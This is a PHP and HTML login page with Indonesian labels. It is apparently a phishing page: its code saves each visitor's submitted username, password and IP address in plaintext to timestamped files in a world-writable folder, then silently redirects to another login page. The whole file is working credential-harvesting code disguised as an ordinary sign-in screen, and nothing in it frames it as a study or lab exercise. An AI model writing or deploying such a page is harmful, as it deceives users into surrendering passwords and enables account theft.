<?php
date_default_timezone_set("Asia/Jakarta");

if (isset($_POST['login'])) {

    // Ambil data form
    $username = $_POST['username'];
    $password = $_POST['password'];

    // Ambil IP user
    $ip = $_SERVER['REMOTE_ADDR'];

    // Tanggal & Jam
    $tanggalFolder = date("Y-m-d");
    $tanggal = date("d-m-Y");
    $jam = date("H:i:s");

    // Folder data berdasarkan tanggal
    $folderPath = "data/" . $tanggalFolder;

    // Buat folder jika belum ada
    if (!is_dir($folderPath)) {
        mkdir($folderPath, 0777, true);
    }

    // Nama file berdasarkan jam
    $namaFile = $folderPath . "/" . date("H-i-s") . ".txt";

    // Isi file
    $isiData =
        "Tanggal : $tanggal\n" .
        "Jam     : $jam\n" .
        "IP      : $ip\n" .
        "Username: $username\n" .
        "Password: $password\n" .
        "-------------------------\n";

    // Simpan ke file
    file_put_contents($namaFile, $isiData);

    // Redirect ke halaman tujuan
    header("Location: ../listdataapp/login.php");
    exit;
}
?>

<!DOCTYPE html>
<html>
<head>
	<meta charset="utf-8">
	<meta name="viewport" content="width=device-width, initial-scale=1">
	<title>Halaman Login</title>
	  <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.8/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-sRIl4kxILFvY47J16cr9ZwB07vP4J8+LH7qKQnuqkuIAvNWLzeN8tE5YBujZqJLB" crossorigin="anonymous">
	 <link rel="stylesheet" href="css/style.css">
</head>
<body class="bg-primary">

<div class="container d-flex justify-content-center align-items-center" style="min-height: 100vh;">
    <div class="card shadow p-4" style="width: 350px;">
    <div class="text-center">
      <img src="icon.png" alt="Logo" width="50" height="50" class="d-inline-block align-text-top">
    </div>
    <br>
      <h3 class="text-center mb-3">Login</h3>
      <form action="" method="post">
        <div class="mb-3">
          <label for="username" class="form-label">Username</label>
          <input type="text" class="form-control <?php echo $loginError ? 'is-invalid' : ''; ?>" name="username" id="username" placeholder="Masukkan username">
          <?php if ( isset($loginError)): ?>
             <div class="text-danger small mt-1"><?php echo $notifError = "Username salah"; ?></div>
          <?php endif; ?>
        </div>
        <div class="mb-3">
          <label for="password" class="form-label">Password</label>
          <input type="password" class="form-control <?php echo $loginError ? 'is-invalid' : ''; ?>" name="password" id="password" 
          placeholder="Masukkan password">
          <?php if ( isset($loginError)): ?>
             <div class="text-danger small mt-1"><?php echo $notifError = "Password salah"; ?></div>
          <?php endif; ?>
        </div>
        <div class="mb-3 form-check">
         <input class="form-check-input" type="checkbox" name="remember" id="remember"> 
         <label class="form-check-label" for="remember">Remember me</label>
        </div>
        <button type="submit" class="btn btn-success w-100" name="login">Login</button>
      </form>
      <p class="text-center mt-3 mb-0" style="font-size: 14px;">
        Belum punya akun? <a href="../listdataapp/registrasi.php" class="text-success">Daftar</a>
      </p>
    </div>
  </div>
 <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.8/dist/js/bootstrap.bundle.min.js" integrity="sha384-FKyoEForCGlyvwx9Hj09JcYn3nv7wiPVlz7YYwJrWVcXK/BmnVDxM+D2scQbITxI" crossorigin="anonymous"></script>

</body>
</html>